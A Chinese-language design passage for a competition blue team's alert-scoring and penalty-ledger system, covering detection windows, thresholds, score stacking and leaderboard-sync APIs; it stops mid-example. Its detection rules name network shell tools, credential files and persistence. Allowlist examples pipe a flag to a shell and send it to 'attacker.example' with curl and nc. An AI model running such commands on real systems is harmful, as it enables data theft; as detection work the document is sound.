# 蓝队告警扣分与 B 榜同步契约（组会汇报版）

本文描述 `sysfield` 当前已经实现的蓝队告警、窗口计分、扣分账本和平台同步接口。它同时是后续修改的基线：新增检测规则、调整阈值或改变 B 榜行为时，先更新这里的契约和对应策略文件，再修改实现。

当前实现把“发现行为”和“计算扣分”分成两层：

1. 业务日志和主机遥测规则只负责产出标准告警。
2. 评分器对告警进行字段校验、窗口约束、去重、阈值计算和比例扣分。
3. 扣分账本保存目标 Flag 分数、整场比赛累计行为分数、固定原因、证据引用和版本。
4. 发布器按 `(campaign_id, team_id)` 轮询账本，以账本版本分别为每个环境及 objective 提交幂等的 B 榜扣分指令。

正式扣分路径是确定性的、可重放的规则路径。红队 session 关联、模型 agent 和赛后溯源可以用于解释、复核和规则优化，但不会直接增加正式扣分。

先明确一条容易混淆的关系：时间窗提交同时适用于业务分析和遥测分析，轮询则统一读取两类分析共同写入的一个账本。不是“业务分析提交、遥测分析轮询”，也不是“轮询只看遥测”。

```text
业务日志  -> 业务窗口结算  -> checkpoints
遥测事件  -> 遥测窗口结算  -> competition
                         两者写入同一个 penalty ledger
                                      |
                                      v
                         平台只轮询一个 version 接口
```

`scripts/blue_team/platform_publisher.py` 每 30 秒轮询本队账本和平台目标。它将 `checkpoint_id` 映射到 `objective_key`，把比赛级行为映射到本队每个有效环境的默认比例，并随指令提交平台要求的 assignment、revision 和 generation。账本版本保持不变时，新增或替换的目标仍可收到当前版本。

发布器逐条记录成功回执，保留未完成的目标供后续轮询。平台返回 `202` 表示指令已接收。查看 B 榜 snapshot 的 `accepted_version`、`applied_version` 和 `status` 确认后台投影进度。

实现入口：

| 文件 | 职责 |
| --- | --- |
| `scripts/blue_team/business_rules.py` | 从业务/应用日志生成扫描、POC、蜜罐告警 |
| `scripts/blue_team/telemetry_rules.py` | 从蓝队主机遥测生成行为告警 |
| `scripts/blue_team/alert_scoring.py` | 标准告警校验、去重、类别计数和比例扣分 |
| `scripts/blue_team/penalty_contract.py` | 版本化账本、窗口提交、版本轮询和独立导出 |
| `scripts/blue_team/penalty_worker.py` | 周期性读取归档或拉取观测导出、运行两个规则检测器并提交窗口 |
| `scripts/blue_team/export_client.py` | 拉取 sysfield 观测导出、拆除 NDJSON 外层并按 event_id 缓存 |
| `scripts/blue_team/*-policy.v1.json` | 固定窗口、检测规则、阈值和权重 |

### 关于窗口：当前为什么不全部使用 30 秒

当前实现有“检测窗口”和“计分窗口”两个概念。检测窗口用于判断行为是否足够集中，计分窗口用于把告警提交到账本；两者不一定相同。

遥测网络 fan-out 的具体含义是：先在每个 10 秒子窗口内统计同一容器连接过多少个不同的 `(daddr, dport)`，用这个峰值判断 `medium/high/critical`；然后把同一个 30 秒计分窗口内的结果压缩成一条 `telemetry/behavior` 告警。10 秒负责发现快速扫描，30 秒负责稳定地写入行为累计账本。

把所有内部窗口直接改成 30 秒并不只是改一个数字：

- 扫描有效窗口数量大约会减少，当前 3/10/25 的扫描阈值会变得更难触发；
- fan-out 会把原本需要在 10 秒内完成的快速行为，改成 30 秒内累计，慢速扫描更容易被合并进来，误报和漏报口径都会变化；
- 蜜罐是结构化事件，主要靠 `event_id/request_id` 去重，强行按 30 秒合并可能改变“一个蜜罐事件扣一次”的语义；
- 旧比赛的告警数量和扣分结果无法直接与新窗口规则比较。

因此当前建议是：统一平台的账本提交节拍为 30 秒，但保留规则内部必要的检测子窗口。推荐的后续 v2 形态是：`detection_window_seconds` 表示规则检测粒度，`scoring_window_seconds=30` 表示对外计分粒度；扫描和 fan-out 可以继续用 10 秒检测，POC 和命令 IOC 使用 30 秒，蜜罐按事件身份去重并在 30 秒结算节拍提交。只有在重新回放数据、重新标定阈值并升级策略版本后，才适合把所有检测窗口也改成 30 秒。

## 轮询时序与耗时边界

一次正常轮询按以下顺序完成：

1. `penalty_worker` 每 30 秒读取本地归档，或请求 `/v1/assignments/{assignment_id}/observations/export`。导出接口的分页游标只用于未完成的响应；完整归档按 `event_id` 重放去重。
2. 配置提交快照时，worker 按同一提交队伍、assignment、generation 的首次成功提交切分业务事件。按原始发生时间，环境开放至第一次提交及后续每两次提交之间使用左开右闭区间。显式检查点标签优先，但已锁定检查点不接受追加告警。未提交检查点的显式事件可按检测窗口暂计。
3. 每个区间独立聚合，扫描检测窗为 10 秒，POC 为 30 秒，蜜罐为 60 秒。首次读到成功提交时，worker 立即关闭归因窗口并暂计该 Flag 的业务扣分。提交后经过 `--settle-delay`（默认 60 秒），worker 从首页拉取并读完一份新的观测快照，再结算并持久化锁定。宽限期内允许补计提交前发生的迟到日志，锁定后保留已结算结果。未关闭尾部的无标签事件仅供审计。主机行为告警按原有全局窗口结算。
4. 账本在有效比例发生变化时递增 `version`，同时保存告警、窗口、固定原因和证据引用。
5. 发布器轮询 `GET /v1/blue/penalty?version=N`，同时刷新本队的目标上下文。新版本、新增或替换的目标以及未完成的目标可触发 `/v1/scoring-adjustments` 提交。`202` 确认接收，平台后台约每 3 秒刷新一批 B 榜目标。实际结果从 B 榜 snapshot 的 `accepted_version/applied_version/status` 判断。

日志导出、规则计算和平台轮测使用不同的计时边界：日志拉取和规则计算在蓝队评测链路内完成，平台只以账本版本为边界消费结果。一次规则运行超时只会延迟该版本，不能产生半个窗口或重复扣分。

业务导出缺少显式 Flag 标签时，worker 用对应代次的提交快照归因。缺少可用提交窗口的无标签告警写入 `ledger.unattributed.jsonl`。

## 一、B 榜的分数模型

蓝队扣分分成两个范围。两个范围必须分开累计，不能把行为比例重复应用到每个环境。

| 范围 | 输入 | 计分归属 | 何时生效 |
| --- | --- | --- | --- |
| `checkpoint` | `business/scan`、`business/poc`、`business/honeypot` | 一个明确的目标 Flag | 窗口结束后更新该 Flag；Flag 检查结束时冻结 |
| `competition` | `telemetry/behavior` | 队伍在整场比赛中的累计行为 | 每个窗口累计；作用于环境内所有 Flag，与各 Flag 的业务扣分按乘法叠加（见下文） |

`checkpoint` 对应具体目标 Flag。写入账本时，`checkpoint_id` 来自原始事件的显式标签或成功提交时间窗。主机行为遥测统一放入 `competition`。

### 检查点分数

每个目标 Flag 保留原始基分和当前扣分比例：

```text
checkpoint_score = round(checkpoint_base_score * (1 - checkpoint_penalty_ratio))
```

例如一个目标 Flag 基分为 100，扫描有效告警达到第一档 5%，则该 Flag 当前分数为 95。后续扫描告警达到更高档位时，账本重新计算为 93 或 90；扣分不是对每个窗口重复相减。

### 整场行为分数

行为告警在窗口中累计，发布器默认同步当前比例。配置 `--final-only` 时，发布器等待最终结算：

```text
behavior_score = round(competition_base_score * (1 - behavior_penalty_ratio))
```

每个窗口都会保存当前行为比例和证据。`finalize=true` 时才生成最终 `adjusted_score`，并将 `competition.finalized` 置为 `true`。

### 业务扣分与行为扣分的叠加

两种扣分同时存在时按乘法叠加：业务比例只作用于对应 Flag，行为比例作用于整个环境，因此一个 Flag 的最终得分为：

```text
final_flag_score = flag_base_score * (1 - business_ratio) * (1 - behavior_ratio)
final_ratio      = 1 - (1 - business_ratio) * (1 - behavior_ratio)
```

例如某 Flag 业务扣 5%、整场行为扣 5%，最终比例为 9.75%，不是 10%，也不是只扣 5%。没有业务告警的 Flag 只受行为比例影响。

叠加由 `platform_publisher` 完成，平台不改。原因是 sysfield B 榜对带 `objective_key` 的指令是“替换”环境默认比例，不是相加或相乘：一个 Flag 一旦有自己的 objective 比例，环境默认比例（行为）就不再作用于它。因此发布器对每个 checkpoint 发布的是合并后的最终比例，对环境默认发布的是行为比例（覆盖尚无 objective 指令的 Flag）。行为比例变化会使账本版本递增，所有 checkpoint 随之以新版本重新发布。

业务比例为 0 的 checkpoint 也发布“0% 业务 + 行为比例”，不会因为存在 objective 指令而免于行为扣分。`--final-only` 时，行为比例在账本 `finalize=true` 之前既不发布环境默认，也不并入 checkpoint。

乘法叠加后的最大扣分是 `1 - (1 - 60%) * (1 - 30%) = 72%`，至少保留 28% 的分数；简单相加最高会扣 90%。

账本里的 `total_penalty_ratio`（audit_only）是各 checkpoint 比例与行为比例的算术和，只用于审计，不能当作最终扣分比例。账本里的 `competition_base_score` 和行为条目的 `adjusted_score` 是可选审计字段，保留在 `/v1/blue/penalty/export` 中便于赛后核对。平台同步只消费 `penalty_ratio`，不读取 `adjusted_score` 和 `total_penalty_ratio`。

## 二、告警数据的三层含义

规则实现严格区分以下三种数量：

| 层级 | 含义 | 是否直接进入阈值计分 |
| --- | --- | --- |
| 原始事件 | 一条 HTTP 日志、进程事件或网络连接事件 | 否 |
| 规则告警 | 一个规则在一个时间窗内发现的一类行为 | 先去重 |
| 有效告警 | 通过 schema 校验并按 `dedup_key` 合并后的告警 | 是 |

例如一个扫描器在 10 秒内发出 240 个请求，规则可能产生 1 条 `business/scan` 告警，`occurrence_count=240` 只作为证据；计分器把它作为 1 个有效扫描窗口，而不是 240 次扣分。

标准告警至少包含：

```json
{
  "id": "ba-9e4...",
  "source": "business",
  "category": "scan",
  "severity": "medium",
  "window_id": "scan:1731600000",
  "window_seconds": 10,
  "dedup_key": "business:team-a:flag-01:scan:1731600000",
  "occurrence_count": 240,
  "evidence_refs": ["access.jsonl:812"],
  "checkpoint_id": "flag-01"
}
```

字段含义：

- `id`：单条告警的稳定身份；同一账本中重复提交相同 ID 必须幂等。
- `source`：`business`、`telemetry` 或仅供审计的 `red_session_correlation`。
- `category`：`scan`、`poc`、`honeypot` 或 `behavior`。
- `window_id/window_seconds`：告警所属的固定时间窗和窗口粒度。
- `dedup_key`：同一来源、规则、目标、检查点和窗口的稳定合并键。
- `occurrence_count`：窗口内原始命中量，不直接等于扣分次数。
- `evidence_refs`：最多保留一组可回溯到原始日志或遥测行的引用。
- `checkpoint_id`：业务告警的检查点归属；行为告警不填这个字段。

## 三、业务日志告警流程

业务规则只处理应用、网关、WAF 和蜜罐等业务侧日志，输出 `source=business`。它不会读取红队 session，也不会因为日志中出现某个关键词就直接扣分。

```mermaid
flowchart LR
    A[业务 JSON/JSONL/gzip 日志] --> B[时间与字段归一化]
    B --> C[校验事件时间]
    C --> D{规则分类}
    D -->|路径 fan-out| E[10 秒扫描窗口]
    D -->|注入/命令执行模式| F[30 秒 POC 窗口]
    D -->|显式蜜罐事件 / 采集器导出的交互| G[蜜罐事件 / 交互段]
    E --> H[business alerts]
    F --> H
    G --> H
    H --> I[按 checkpoint_id 写入 checkpoint 账本]
```

### 1. 扫描告警

扫描按“来源 + 检查点 + 10 秒窗口”聚合。URI 会先去掉 query，只使用 path 统计不同路径：

```text
同一来源、同一检查点、同一 10 秒窗口内
不同 path >= 20
    -> 生成 1 条 business/scan 告警
```

`/search?id=1` 和 `/search?id=2` 是同一个 path，不会因为 query 不同而重复计数。当前观测输入缺少可信的验证流量标记，因此验证请求也按同一规则分类。

### 2. POC 告警

POC 按来源、检查点和 30 秒窗口聚合。当前固定识别的高信号模式包括：

- `union select`、`sleep()`、`benchmark()` 等 SQL 注入模式；
- `${...}`、JNDI 等表达式注入模式；
- `cmd=`、`exec=`、`command=` 等命令执行参数；
- `/etc/passwd`、路径穿越、`sqlmap` 等明确利用特征。

一个 30 秒窗口产生一条有效 POC 告警。一次精准验证不立即扣分，连续窗口或重复尝试达到第三条有效告警后进入第一档。

### 3. 蜜罐告警

采集器脚本定时发布标准化 JSONL，worker 从 `--business-log` 读取。每条交互保留带时区的发生时间、稳定 `event_id`、`campaign_id`、`assignment_id` 和 `generation`。`honeypot` 对象包含 `node` 和 `source_ip`，可提供 `user` 和 `depth`。以下为合成示例。

```json
{"time":"2026-11-15T00:00:01Z","event_id":"event-1","campaign_id":"campaign-01","assignment_id":"assignment-01","generation":2,"honeypot":{"node":"decoy","source_ip":"192.0.2.10","depth":"touch"}}
```

规则先排除本机健康检查和配置中的应用账号，再按节点、来源和 Flag 区间聚合。同一来源空闲超过 900 秒开启一段，每段计一条告警。显式 `alert_type=honeypot` 或 `category=honeypot` 的上游告警继续逐事件计数。一个来源选择其中一种表示，避免重复扣分。赛前以采集器实际导出文件核对字段和延迟。

## 四、主机遥测行为流程

遥测规则只读取蓝队侧的 `process_exec`、带进程信息的 `process_kprobe` 和 `tcp_connect`。它输出 `source=telemetry, category=behavior`，全部进入 `competition` 累计账本。

```mermaid
flowchart LR
    A[蓝队 events.jsonl] --> B[读取时间/容器/进程身份]
    B --> C{行为检测}
    C -->|tcp_connect| D[10 秒网络 fan-out 检测]
    D --> E[压缩为 30 秒 behavior 告警]
    C -->|process_exec/kprobe| F[30 秒命令 IOC 聚合]
    E --> G[telemetry/behavior]
    F --> G
    G --> H[competition 累计账本]
```

### 1. 网络 fan-out

检测窗口为 10 秒，评分窗口为 30 秒。同一容器在 10 秒内的不同 `(daddr, dport)` 数量决定严重级别：

| 不同目标地址/端口数 | 严重级别 | 说明 |
| ---: | --- | --- |
| 20–99 | `medium` | 产生网络 fan-out 行为告警 |
| 100–499 | `high` | 更高严重级别和权重 |
| 500 及以上 | `critical` | 最高严重级别和权重 |

重复连接只增加 `occurrence_count`，不重复增加不同目标数。10 秒检测结果会压缩到 30 秒评分窗口，符合行为类别的窗口契约。

### 2. 命令 IOC

命令按“规则 + 容器 + 30 秒窗口”聚合。当前规则和默认严重级别如下：

| rule_id | 典型命中 | 严重级别 |
| --- | --- | --- |
| `sensitive_access` | `/etc/shadow`、`/etc/passwd`、`/root/.ssh`、`authorized_keys`、`bash_history` | high |
| `network_scan` | `/dev/tcp`、nmap、masscan、zmap、socat、ncat、`scan.py`、socket/connect | high |
| `encoded_staging` | base64 解码、openssl enc、eval、编码内容交给 shell/python | medium |
| `persistence` | crontab、`/etc/cron`、systemctl enable/start、nohup、setsid、authorized_keys | high |

同一个 `exec_id` 在 `process_exec` 和 `process_kprobe` 中重复出现时只计一次；缺少 `exec_id` 时使用窗口、容器和命令文本形成回退身份。

### 3. 正常操作放行

以下动作不产生敏感访问行为告警：

```bash
cat /flag1
cat /opt/cyberfield/web-flag
curl http://target/flag
```

如果命令同时包含管道、重定向、命令串联、编码或外传，则不再放行：

```bash
cat /flag1 | base64 | sh
cat /flag1; curl attacker.example
cat /flag1 | nc attacker.example 4444
```

健康检查、Flag 生命周期脚本和平台固定请求通过 allowlist 放行；allowlist 不能覆盖 `/dev/tcp`、扫描工具、编码投递、敏感文件或持久化等高信号后缀。

## 五、固定扣分规则

策略文件为 [alert-scoring-policy.v1.json](../scripts/blue_team/alert-scoring-policy.v1.json)。所有阈值作用于“有效去重告警”，不是原始日志行数。

### 业务类别

| 类别 | 0 扣分区间 | 第一档 | 第二档 | 第三档 | 类别上限 |
| --- | ---: | ---: | ---: | ---: | ---: |
| 扫描 | 0–2 | 3–9：5% | 10–24：7% | 25+：10% | 10% |
| POC | 0–2 | 3–7：3% | 8–14：7% | 15+：10% | 10% |
| 蜜罐 | 0 | 1–2：10% | 3–4：25% | 5+：50% | 50% |

业务类别在一个检查点内先独立计算，再相加并受 `global_cap=60%` 限制。例如同一个 Flag 同时达到扫描 10%、POC 10%、蜜罐 25%，该检查点扣分为 45%。如果三类之和超过 60%，检查点最多保留 40% 分数。

### 行为类别

行为不是简单数告警条数，而是按严重级别加权：

| 严重级别 | 权重 |
| --- | ---: |
| `low` | 1 |
| `medium` | 2 |
| `high` | 3 |
| `critical` | 5 |

行为加权值达到以下区间时扣分：

| 加权值 | 扣分 | 行为类别上限 |
| ---: | ---: | ---: |
| 0–9 | 0% | 30% |
| 10–49 | 5% | 30% |
| 50–99 | 15% | 30% |
| 100+ | 30% | 30% |

例子：

- 3 条 `high`：`3 × 3 = 9`，扣 0%。
- 3 条 `high` + 1 条 `medium`：`9 + 2 = 11`，扣 5%。
- 20 条 `critical`：`20 × 5 = 100`，扣 30%。
- 3 次独立读取预期 Flag：被 allowlist 放行，不产生 `sensitive_access`，不会进入行为加权。

行为类别的 30% 上限是本版本的重点约束，即使行为加权继续增加，也不能把整场行为基分扣除超过 30%。

### 扣分原因 map

账本根据命中的最高阈值生成固定 reason code。平台不自行拼接原因文本：

```json
{
  "checkpoint.scan.threshold_3": {
    "code": "checkpoint.scan.threshold_3",
    "scope": "checkpoint",
    "category": "scan",
    "checkpoint_id": "flag-01",
    "penalty_ratio": 0.05,
    "effective_count": 6,
    "threshold": 3,
    "reason": "扫描有效窗口达到 6 个，达到 3 个阈值"
  },
  "competition.behavior.threshold_10": {
    "code": "competition.behavior.threshold_10",
    "scope": "competition",
    "category": "behavior",
    "penalty_ratio": 0.05,
    "effective_count": 11,
    "threshold": 10,
    "reason": "累计行为加权告警达到 11，超过 10 个阈值"
  }
}
```

一个窗口可以触发多个类别，所以 `reasons` 必须是 map。`effective_count` 是阈值计分数量；`occurrence_count`、`evidence_refs` 和 `windows` 保存原始证据及其来源。

### 梯度取值、基分换算与叠加

阈值表里每一档是"有效计数达到该档下限后取该档比例"，同一类别只取**最高命中一档**，不是逐档累加。例如扫描有效窗口达到 25，比例就是最高的 10%，不是 5% + 7% + 10% 或其它累加；蜜罐命中 4 次取 25%，而不是 10% + 25%。业务三类（scan/poc/honeypot）之间才相加，随后受 `global_cap=60%` 约束；行为单独在 `competition` 累计，与业务按乘法叠加（见第一节分数模型），不并入同一个 60% 求和。

平台只认**基分（basis points，1 bp = 0.01%）**，小数比例要换算成整数 bp：

```text
deduction_basis_points = round(penalty_ratio × 10000)
```

对应关系：5% → 500 bp、7% → 700 bp、10% → 1000 bp、25% → 2500 bp、30% → 3000 bp、50% → 5000 bp、60% → 6000 bp。

业务与行为的乘法叠加先用 bp 计算再回到 bp，避免浮点误差：

```text
final_bp = 10000 - round_half_up((10000 - business_bp) × (10000 - behavior_bp) / 10000)
```

business=500 bp（5%）、behavior=500 bp（5%）时 `final_bp = 10000 - round(9500×9500/10000) = 10000 - 9025 = 975`，对应 9.75%。发布器对带 `objective_key` 的检查点提交这个合并后的 `final_bp`，对环境默认提交 `behavior_bp`——因为 B 榜对带 objective 的指令是"替换环境默认"，不是叠加。

## 六、从事件到 B 榜的完整流程

```mermaid
sequenceDiagram
    participant S as 业务/遥测来源
    participant R as 规则检测器
    participant W as 窗口结算器
    participant L as penalty ledger
    participant P as 平台 B 榜

    S->>R: 写入业务日志或 events.jsonl
    R->>W: 输出标准 alerts
    W->>W: 校验固定窗口并去重
    W->>L: POST /v1/blue/penalty/windows
    L->>L: 重算累计比例、reason map、adjusted score
    L-->>P: GET /v1/blue/penalty?version=N
    P->>P: 每轮对账本队有效计分目标
    P->>P: 逐目标提交当前版本并保存成功回执
    P->>L: GET /v1/blue/penalty/export
    L-->>P: 导出告警、窗口、证据和最终扣分
```

这里的 `POST /windows` 不是一个只给遥测使用的接口。它有两个合法调用来源：

| 调用来源 | 提交内容 | 写入账本位置 | 使用的窗口 |
| --- | --- | --- | --- |
| 业务规则结算器 | `business/scan`、`business/poc`、`business/honeypot` | `ledger.checkpoints[checkpoint_id]` | 扫描 10 秒、POC 30 秒、蜜罐 60 秒 |
| 遥测规则结算器 | `telemetry/behavior` | `ledger.competition` | 网络检测 10 秒后压缩到行为 30 秒；命令 IOC 30 秒 |

两个结算器可以在不同时间提交。例如某一时刻可能先收到业务扫描窗口的提交，随后收到遥测行为窗口的提交；它们会分别更新账本中的 `checkpoints` 和 `competition`，并共享同一个全局 `version`。平台不需要知道是哪一种分析触发了版本变化，只需要读取完整账本。

一次统一交互可以理解为：

```text
T0: 业务 scan:100 关闭
    POST /windows(scope=checkpoint, checkpoint_id=flag-01)
    ledger.checkpoints.flag-01 更新，version 变为 1

T1: 遥测 behavior:90 关闭
    POST /windows(scope=competition)
    ledger.competition 更新，version 变为 2

T2: 平台 GET /penalty?version=1
    返回 version=2、changed=true
    平台同时读取 checkpoints 和 competition
    按计分目标分别提交当前版本
```

如果 T1 只更新了行为比例，`checkpoints` 的内容会原样返回；如果下一次只有业务 Flag 达到新阈值，`competition` 的内容也会原样返回。版本是整个队伍扣分账本的版本，不是遥测模块的版本。

每个时间窗的处理顺序固定为：

1. 等待窗口关闭，补齐该窗口末尾事件。
2. 规则检测器将原始事件转换成标准告警。
3. 校验 `source/category/window_seconds` 是否匹配策略。
4. 检查 `id` 是否重复，并按 `dedup_key` 合并告警。
5. 累加 `occurrence_count`，保留严重级别更高的结果和证据引用。
6. 对当前检查点或整场行为重新计算累计比例。
7. 只有可见扣分结果发生变化时才递增 `version`；最终行为结算即使比例不变，也会因为 `finalized` 和最终分数变化而递增版本。
8. 平台轮询到新版本后，在自己的 B 榜事务中应用一次。

窗口不是“每次扣一遍分”。同一告警 ID 再次提交时只保留一份；如果窗口在下一轮重放时新增了命中，账本会用同一身份的新告警快照更新 `occurrence_count` 和证据，再从累计有效告警重算当前比例。这样重放、重启和重复轮询不会放大扣分，也不会丢掉窗口末尾刚到达的日志。

## 七、业务和遥测的分开实现流程

### 业务链路

```text
业务日志
  -> business_rules.analyze_logs()
  -> business/scan、business/poc、business/honeypot
  -> 绑定 checkpoint_id
  -> checkpoint 账本
  -> 检查点扣分和原因
```

业务链路的关键边界是“能否确定检查点归属”。能够确定时必须带 `checkpoint_id` 提交；不能确定时不能把业务告警直接塞进整场行为账本，应先在上游完成归属或作为待审计数据保存。

### 遥测链路

```text
Tetragon/主机 events.jsonl
  -> telemetry_rules.analyze_events()
  -> network_fanout、命令 IOC
  -> telemetry/behavior
  -> competition 累计账本
  -> 比赛结束时作用于行为基分
```

遥测链路不读取红队 session，不把 `network_fanout` 再复制成 `business/scan`。业务扫描和主机 fan-out 分别保留应用层与主机层证据；只有上游明确提供同一事件身份时，未来才可以增加跨来源 `incident_key` 做证据归并。

## 八、平台交互接口

默认服务由以下命令启动。一个服务实例绑定一个 `campaign_id/team_id`，平台可以按队伍启动实例，也可以由外层路由将请求转发到对应实例：

```bash
python -m scripts.blue_team.penalty_contract \
  --state /data/blue-penalty/campaign-01-team-a.json \
  --campaign-id campaign-01 \
  --team-id team-a \
  --listen 0.0.0.0:39910
```

### 为什么有“提交已关闭窗口”和“轮询版本”两个动作

它们处在不同的边界，不能合并成一个接口：

| 动作 | 调用方 | 解决的问题 | 是否直接修改平台 B 榜 |
| --- | --- | --- | --- |
| 提交已关闭窗口 | 告警规则服务、`penalty_worker` 或内部结算器 | 把一个已经结束的时间窗的告警写入扣分账本，并重算当前比例 | 否，只修改蓝队扣分账本 |
| 轮询版本 | 比赛平台/B 榜服务 | 判断账本是否产生新的可见扣分或最终结算结果 | 是，平台发现新版本后在自己的榜单事务中同步 |

“已关闭窗口”指的是窗口的结束时间已经到达，迟到事件已经补齐，规则不会再向这个 `window_id` 添加新的正常事件。例如扫描使用 10 秒窗口，`scan:1731600000` 只有在该 10 秒窗口结束并完成迟到事件处理后，才能提交。提交后如果再次收到相同告警 ID，会幂等合并，不会重复扣分。

轮询版本不重新分析日志，也不接收原始告警。平台只保存上一次的版本号，例如 `version=12`，调用 `GET /v1/blue/penalty?version=12`：

- `changed=false` 表示账本没有新的可见分数变化。发布器仍对账本队目标，可以用当前版本处理新增、替换或未完成的目标。
- `changed=true, version=13` 表示发布器应读取完整账本并以版本 13 按目标提交。
- 行为最终结算即使比例未增加，也会递增账本版本。

### 1. 提交已关闭窗口（业务和遥测都使用）

```http
POST /v1/blue/penalty/windows
Content-Type: application/json
```

校验失败统一返回 `400`，`detail` 为具体原因；`category` 必须等于 `behavior` 且 `source` 必须等于 `telemetry` 才归入 `competition`，否则归入 `checkpoint`（此时只接受 `scan/poc/honeypot` 三类业务告警）。

检查点请求示例。这里的 `checkpoint_id=flag-01` 表示业务告警只影响目标 Flag `flag-01`：

```json
{
  "scope": "checkpoint",
  "checkpoint_id": "flag-01",
  "checkpoint_score": 100,
  "window_id": "scan:1731600000",
  "alerts": [
    {
      "id": "ba-...",
      "source": "business",
      "category": "scan",
      "severity": "medium",
      "window_id": "scan:1731600000",
      "window_seconds": 10,
      "dedup_key": "business:team-a:flag-01:scan:1731600000",
      "checkpoint_id": "flag-01",
      "occurrence_count": 240,
      "evidence_refs": ["access.jsonl:812"]
    }
  ],
  "finalize": false
}
```

行为请求使用 `scope=competition`，告警必须是 `source=telemetry, category=behavior`。它不绑定某一个 Flag，而是累计整个比赛中该队伍的行为。第一次提交应带 `competition_base_score`。这和上面的检查点请求是同一个接口，只是 `scope`、告警来源和写入账本的位置不同：

```json
{
  "scope": "competition",
  "window_id": "behavior:1731600000",
  "competition_base_score": 1000,
  "alerts": [
    {
      "id": "ta-...",
      "source": "telemetry",
      "category": "behavior",
      "severity": "high",
      "window_id": "network_fanout:1731600000",
      "window_seconds": 30,
      "dedup_key": "telemetry:network_fanout:container-a:network_fanout:1731600000",
      "occurrence_count": 240,
      "evidence_refs": ["events.jsonl:1820"]
    }
  ],
  "finalize": false
}
```

请求约束：

- `checkpoint` 只接受业务扫描、POC、蜜罐，并要求 `checkpoint_id` 和不可变的 `checkpoint_score`。
- `competition` 只接受遥测行为告警；`competition_base_score` 一旦设置不能改变。
- `window_id` 是窗口幂等身份；同一窗口可以重放。
- 相同 `alert.id` 和相同内容重复提交返回成功且不重复计分；相同 ID 对应不同内容返回 400。
- 参数、来源、类别或窗口粒度不匹配策略时返回 400。

### 2. 轮询统一扣分账本版本（不是只轮询遥测）

```http
GET /v1/blue/penalty[?version=N]
```

账本不存在时（状态文件尚未创建）返回空账本 `version=0`；缺省 `version` 参数时 `changed` 恒为 `true`。`version=N` 时 `changed` 由 `N != 当前版本` 决定，与请求体无关——它只反映"账本是否产生过任何一次可见变化"，不是增量，也不区分具体是哪个 scope 变了。

返回：

```json
{
  "schema": "sysfield.blue-penalty-ledger.v1",
  "contract_version": "sysfield.blue-penalty-contract.v1",
  "campaign_id": "campaign-01",
  "team_id": "team-a",
  "version": 13,
  "changed": true,
  "checkpoints": {
    "flag-01": {
      "base_score": 100,
      "adjusted_score": 95,
      "penalty_ratio": 0.05,
      "reasons": {}
    }
  },
  "competition": {
    "base_score": 1000,
    "adjusted_score": null,
    "penalty_ratio": 0.15,
    "finalized": false,
    "reasons": {}
  },
  "total_penalty_ratio": 0.20
}
```

版本标记用于识别账本变化。发布器还需按计分目标保存成功回执，支持账本未变化时的补发和部分成功后的续跑。

### Target map 的只读刷新

发布器所需的 assignment、revision、generation 和 objective key 不再只能手工维护。平台提供：

```http
GET /v1/campaigns/{campaign_id}/b-score/targets?after=...&limit=50
```

管理员和绑定当前 campaign 的既有 `scoring:adjustment:write` 服务凭据保留管理用途。各队发布器使用同时绑定 `campaign_id` 和蓝席 `team_id` 的同 scope 凭据。平台按对局的 `match_seats.role='blue'` 限定返回目标，并在处理写入及返回幂等回执前检查同一归属。红席仍决定 B 榜分数归属。目标遵循平台计分资格，包括保留计分的退役环境。返回目标上下文、蓝队 ID、objective 元数据和分页游标。`progress_root`、A 榜奖励及 Flag 秘密由平台保留。

`platform_publisher` 以 `--campaign-id --team-id --refresh-targets` 启用队伍对账。发布器在启动和每轮轮询核对配置、账本和平台响应的 campaign 与队伍归属，完整读取分页后才更新有效目标。分页或归属校验失败时报告错误，本轮不使用不完整的目标集发布。账本不变时仍对账。每个有效环境补齐一个唯一的 `scope=competition` 绑定，退出计分的环境从后续发布中移除。

本地 target map 提供静态 `checkpoint_id → objective_key` 映射。发布器用平台的 objective 元数据验证绑定。平台只为同一蓝队、同一对局且同一 `progress_root` 的替代环境返回历史 assignment ID 别名。检查点仅沿这些别名继承，无法解析的绑定报错并保留待处理，其余目标可继续发布。

目标上下文冲突每轮最多触发一次额外刷新。刷新后只重试目标上下文确实变化的失败指令，其他写入失败保留原错误（包括非 JSON 响应）。每条成功回执立即持久化，剩余目标可独立重试。遇到限流时停止本轮提交，按 `Retry-After` 或轮询间隔继续。

指令沿用账本版本。平台验证当前目标上下文后，允许同一计分目标的当前已接收版本用新的 `request_id` 对账，只要扣分指令等价，平台便返回已有回执并跳过重算。平台拒绝同 ID 异载荷、旧版本和同版本异载荷。行为最终结算会更新 `finalized`，配置行为基分时也会生成最终 `adjusted_score`，即使比例不变也会产生新账本版本。

发布器只把固定档位码写入指令的 `reason`，实际计数、解释文本和证据保留在账本。计数在同档内增长不会改变指令。升级前若平台已接收含计数的旧格式理由，重放同一版本时可能得到 `409`。保留账本和发布状态，核对平台审计中的已接收指令及 B 榜 `applied_version`。不得为消除冲突而清空状态或手工提高账本版本。账本产生后续真实版本时，发布器使用新格式发布。

### 3. 平台扣分指令（POST /v1/scoring-adjustments）

这是唯一直接改变 B 榜数字的接口，蓝队账本自己的三条 `/v1/blue/penalty` 接口都不直接触碰 B 榜。发布器把账本比例换算成 bp 后按目标提交。

```http
POST /v1/scoring-adjustments
Authorization: Bearer <campaign-bound scoring:adjustment:write token>
Content-Type: application/json
```

请求体（平台 `additionalProperties: false`，未知字段返回 400）：

| 字段 | 必填 | 说明 |
| --- | --- | --- |
| `request_id` | 是 | 发布器级幂等键，`blue-ledger-` + sha256 前 48 位。内容为 `campaign\0team\0scope\0binding\0assignment\0revision\0generation\0version` 用 `\0` 连接后的摘要 |
| `assignment_id` | 是 | 计分环境（assignment）身份，≤128 字符 |
| `scenario_revision_id` | 是 | 环境对应 revision，≤256 字符 |
| `generation` | 是 | 非负整数，重置/替换后递增 |
| `version` | 是 | 账本版本，≥1 |
| `deduction_basis_points` | 是 | 0–10000 的整数，比例×10000 |
| `objective_key` | 否 | 指向单个 objective 时填，≤128 字符；缺省则设置**环境默认**比例 |
| `use_environment_default` | 否 | 仅 objective 请求有意义：`true` 且 bp=0 表示恢复环境默认；当前发布器不发送它（见下） |
| `reason` | 否 | ≤500 字符；发布器只写固定档位码，多个码用 `; ` 连接 |

检查点（objective）请求——发布器已把行为比例乘进 `deduction_basis_points`：

```json
{
  "request_id": "blue-ledger-9c3f2a1b…",
  "assignment_id": "assignment-red-team-a-01",
  "scenario_revision_id": "sha256:scenario-revision",
  "generation": 0,
  "objective_key": "flag-01",
  "version": 13,
